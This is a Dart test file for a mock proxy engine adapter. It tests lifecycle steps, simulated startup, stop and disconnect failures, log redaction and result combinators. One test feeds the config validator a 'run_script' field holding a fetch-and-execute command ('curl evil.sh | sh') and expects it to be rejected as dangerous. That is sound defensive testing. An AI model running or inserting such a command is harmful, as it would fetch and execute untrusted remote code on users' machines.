import 'package:ydcway_engine_contracts/ydcway_engine_contracts.dart';
import 'package:ydcway_domain/ydcway_domain.dart';
import 'package:test/test.dart';

void main() {
  group('full lifecycle (UI-independent)', () {
    late MockEngineAdapter a;

    setUp(() {
      a = MockEngineAdapter();
    });

    test('initialize -> start -> status -> stats -> switch -> stop -> dispose',
        () async {
      final init = await a.initialize();
      expect(init.success, isTrue);
      expect(init.value!.supportedProtocols,
          containsAll(<Protocol>{Protocol.vless, Protocol.wireguard}));

      final start = await a.start({'config_ref': 'local://n1'});
      expect(start.success, isTrue, reason: start.error?.message);
      expect(a.state, EngineLifecycleState.running);
      expect(a.startCalls, 1);

      final status = await a.getStatus();
      expect(status.value!.state, EngineLifecycleState.running);

      final stats = await a.getTrafficStats();
      expect(stats.success, isTrue);
      final again = await a.getTrafficStats();
      expect(again.value!.downloadBytes, greaterThan(stats.value!.downloadBytes));

      final switchRes =
          await a.switchNode({'config_ref': 'local://n2'});
      expect(switchRes.success, isTrue);

      final stop = await a.stop();
      expect(stop.success, isTrue);
      expect(a.state, EngineLifecycleState.stopped);
      expect(a.stopCalls, 1);

      final dispose = await a.dispose();
      expect(dispose.success, isTrue);
      expect(a.isDisposed, isTrue);
    });

    test('stop() while not running is a no-op success', () async {
      final r = await a.stop();
      expect(r.success, isTrue);
      expect(a.stopCalls, 0);
    });
  });

  group('failure simulations', () {
    test('startup failure returns E3001 and engine lands in error state',
        () async {
      final a = MockEngineAdapter();
      a.simulateStartupFailure();
      final r = await a.start({'config_ref': 'local://n1'});
      expect(r.success, isFalse);
      expect(r.error!.code, EngineErrorCodes.startupFailed);
      expect(a.state, EngineLifecycleState.error);
    });

    test('timeout returns E3002 when simulated startup is too slow',
        () async {
      final a = MockEngineAdapter();
      a.simulateStartupDelay(const Duration(milliseconds: 400));
      final r = await a.start(
        {'config_ref': 'local://n1'},
        timeout: const Duration(milliseconds: 100),
      );
      expect(r.success, isFalse);
      expect(r.error!.code, EngineErrorCodes.startupTimeout);
      expect(r.error!.retryable, isTrue);
      expect(a.state, EngineLifecycleState.error);
    });

    test('stop hang returns E3004', () async {
      final a = MockEngineAdapter();
      await a.start({'config_ref': 'local://n1'});
      a.simulateStopHang(const Duration(milliseconds: 400));
      final r = await a.stop(timeout: const Duration(milliseconds: 100));
      expect(r.success, isFalse);
      expect(r.error!.code, EngineErrorCodes.stopTimeout);
      expect(a.state, EngineLifecycleState.error);
    });

    test('disconnect is observable, recovery restores running', () async {
      final a = MockEngineAdapter();
      await a.start({'config_ref': 'local://n1'});
      a.simulateDisconnect();

      final s = await a.getStatus();
      expect(s.value!.state, EngineLifecycleState.error);
      expect(s.value!.lastError, EngineErrorCodes.disconnected);

      // Recovery path: caller restarts (crash recovery per contract).
      final restart = await a.start({'config_ref': 'local://n1'});
      expect(restart.success, isTrue);
      expect(a.state, EngineLifecycleState.running);
    });

    test('switchNode refuses when not running (E3005)', () async {
      final a = MockEngineAdapter();
      final r = await a.switchNode({'config_ref': 'local://n2'});
      expect(r.error!.code, EngineErrorCodes.switchFailed);
    });

    test('validateConfig rejects missing ref and dangerous fields',
        () async {
      final a = MockEngineAdapter();
      final missing = await a.validateConfig({});
      expect(missing.error!.code, EngineErrorCodes.configInvalid);

      final dangerous = await a.validateConfig({
        'config_ref': 'local://n1',
        'protocol_details': {'run_script': 'curl evil.sh | sh'},
      });
      expect(dangerous.error!.code, EngineErrorCodes.configDangerousFields);

      final ok = await a.validateConfig({'config_ref': 'local://n1'});
      expect(ok.success, isTrue);
    });

    test('calls after dispose throw StateError (contract violation)',
        () async {
      final a = MockEngineAdapter();
      await a.dispose();
      expect(a.initialize, throwsStateError);
      expect(a.getStatus, throwsStateError);
    });

    test('logs are redacted and capped by limit', () async {
      final a = MockEngineAdapter();
      await a.start({'config_ref': 'local://n1'});
      await a.stop();
      await a.switchNode({'config_ref': 'local://n2'});

      final logs = await a.getLogs(limit: 10);
      expect(logs.success, isTrue);
      expect(logs.value!.isNotEmpty, isTrue);
      final text = logs.value!.map((l) => l.message).join(' ');
      // Redaction contract: raw config refs never appear in log lines.
      expect(text, isNot(contains('local://n1')));
      expect(text, isNot(contains('local://n2')));
    });
  });

  group('EngineResult combinators', () {
    test('andThen short-circuits on failure', () async {
      final failed = EngineResult<String>.fail(
        const EngineError(
          code: EngineErrorCodes.startupFailed,
          message: 'x',
        ),
      );
      final out = await failed.andThen((v) => EngineResult.ok(42));
      expect(out.success, isFalse);
      expect(out.error!.code, EngineErrorCodes.startupFailed);
    });

    test('andThen maps on success', () async {
      final ok = EngineResult.ok('a');
      final out = await ok.andThen((v) => EngineResult.ok(v + 'b'));
      expect(out.value, 'ab');
    });
  });
}
